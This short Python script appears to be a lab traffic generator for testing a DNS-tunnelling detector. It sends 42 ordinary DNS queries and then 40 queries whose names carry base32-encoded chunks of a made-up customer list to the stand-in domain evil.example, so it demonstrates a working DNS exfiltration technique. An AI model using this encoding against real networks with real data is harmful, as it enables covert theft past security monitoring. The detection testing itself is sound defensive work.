"""Lab only: 42 normal DNS questions, then 40 that hide made-up data. The target is fixed on purpose."""

import socket
from base64 import b32encode

from scapy.all import DNS, DNSQR

sender = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)


def ask(name):
    # Nobody answers on the victim, and .example names do not exist: only the questions matter.
    sender.sendto(bytes(DNS(qd=DNSQR(qname=name, qtype="TXT"))), ("victim", 53))


# Normal names go first: a false alarm here would be printed before the real one.
for word in ("www", "mail", "img", "shop", "news", "api"):
    for number in range(1, 8):
        ask(f"{word}{number}.shop.example")

secret = b"made-up customer list: asha, mumbai, order 1042; " * 25
for start in range(0, 40 * 30, 30):
    ask(b32encode(secret[start:start + 30]).decode() + ".evil.example")
print("sent 42 normal and 40 hidden-data questions")
